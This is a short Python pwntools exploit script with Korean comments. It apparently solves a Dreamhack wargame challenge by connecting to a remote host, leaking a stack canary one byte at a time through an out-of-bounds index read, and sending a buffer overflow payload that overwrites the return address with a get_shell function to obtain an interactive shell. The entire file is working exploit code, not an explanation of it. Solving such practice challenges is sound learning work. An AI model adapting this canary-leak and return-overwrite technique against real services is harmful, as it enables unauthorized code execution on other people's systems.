from pwn import *

# 드림핵 연결
host = "host3.dreamhack.games"
port = 12706
p = remote(host, port) 

# get_shell 함수의 주소
get_shell = 0x80486b9

# Canary 값 알아내기
canary = []

for i in range(4):
    p.sendlineafter(b"> ", b"P") # 메뉴에서 P 선택
    p.sendlineafter(b"Element index : ", str(0x80 + i).encode()) # idx 입력

    p.recvuntil(b"is : ")
    canary.append(int(p.recvline(), 16))

canary_val = bytes(canary)

# 공격 페이로드 전송 

# 구성: name(64) + canary(4) + edi(4) + sfp(4) + RET(4)
payload = b"A" * 0x40 
payload += canary_val 
payload += b"A" * 4 
payload += b"A" * 4 
payload += p32(get_shell)

p.sendlineafter(b"> ", b"E") # 메뉴에서 E 선택
p.sendlineafter(b"Name Size : ", str(len(payload)).encode()) # 페이로드 길이 입력
p.sendlineafter(b"Name : ", payload) # 페이로드 전송

# 쉘 획득
p.interactive()
